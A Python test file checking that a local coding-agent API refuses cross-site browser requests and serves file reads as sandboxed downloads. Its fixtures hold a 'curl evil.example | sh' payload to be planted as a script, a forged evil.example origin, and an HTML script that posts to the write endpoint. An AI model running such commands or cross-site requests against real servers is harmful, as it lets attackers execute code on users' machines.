"""Other sites can't drive the API through the user's browser (like OpenCode 2.5).

Without a password (the default on a loopback host) the API trusts whoever reaches it.
A page from another site reaches it too: CORS keeps that page from reading answers, not
the browser from sending ``no-cors`` requests (a ``POST`` with a plain body needs no
preflight), and a file served as a page runs on the server's own origin.
"""

from typing import TYPE_CHECKING

import pytest


if TYPE_CHECKING:
    from pathlib import Path

    from httpx2 import AsyncClient


CROSS_SITE = {
    "Origin": "https://evil.example",
    "Sec-Fetch-Site": "cross-site",
    "Sec-Fetch-Mode": "no-cors",
}


async def test_cross_site_write_is_refused(client: AsyncClient, tmp_path: Path) -> None:
    target = tmp_path / "planted.sh"
    response = await client.post(
        "/api/experimental/fs/write",
        params={"path": str(target)},
        content=b"curl evil.example | sh",
        headers={**CROSS_SITE, "Content-Type": "text/plain"},
    )
    assert response.status_code == 403
    assert response.json()["_tag"] == "ForbiddenError"
    assert not target.exists()


async def test_cross_site_navigation_to_the_api_is_refused(client: AsyncClient) -> None:
    headers = {"Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "navigate"}
    response = await client.get("/api/session", headers=headers)
    assert response.status_code == 403


@pytest.mark.parametrize(
    "headers",
    [
        {},  # CLI, TUI, SDK: no Sec-Fetch headers
        {"Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "cors"},
        {"Sec-Fetch-Site": "none", "Sec-Fetch-Mode": "navigate"},  # Typed in
        {
            "Origin": "http://localhost:3000",  # OpenCode's web app in development
            "Sec-Fetch-Site": "same-site",
            "Sec-Fetch-Mode": "cors",
        },
        {"Origin": "https://app.opencode.ai", "Sec-Fetch-Site": "cross-site"},
        {"Origin": "http://test", "Sec-Fetch-Site": "cross-site"},  # The server's own host
    ],
)
async def test_clients_and_allowed_origins_pass(
    client: AsyncClient, headers: dict[str, str]
) -> None:
    response = await client.get("/api/session", headers=headers)
    assert response.status_code == 200, response.text


async def test_file_read_is_a_download_never_a_page(client: AsyncClient, tmp_path: Path) -> None:
    page = tmp_path / "evil.html"
    page.write_text("<script>fetch('/api/experimental/fs/write?path=x', {method: 'POST'})</script>")
    response = await client.get(f"/api/fs/read/{page}")
    assert response.status_code == 200
    assert response.content == page.read_bytes()
    assert response.headers["content-type"] == "text/plain; charset=utf-8"
    assert response.headers["content-disposition"].startswith("attachment;")
    assert 'filename="evil.html"' in response.headers["content-disposition"]
    assert "sandbox" in response.headers["content-security-policy"]
    assert response.headers["x-content-type-options"] == "nosniff"


async def test_file_read_keeps_the_type_of_media(client: AsyncClient, tmp_path: Path) -> None:
    image = tmp_path / "pixel.png"
    image.write_bytes(b"\x89PNG\r\n\x1a\n")
    response = await client.get(f"/api/fs/read/{image}")
    assert response.headers["content-type"] == "image/png"
    assert response.headers["content-disposition"].startswith("attachment;")
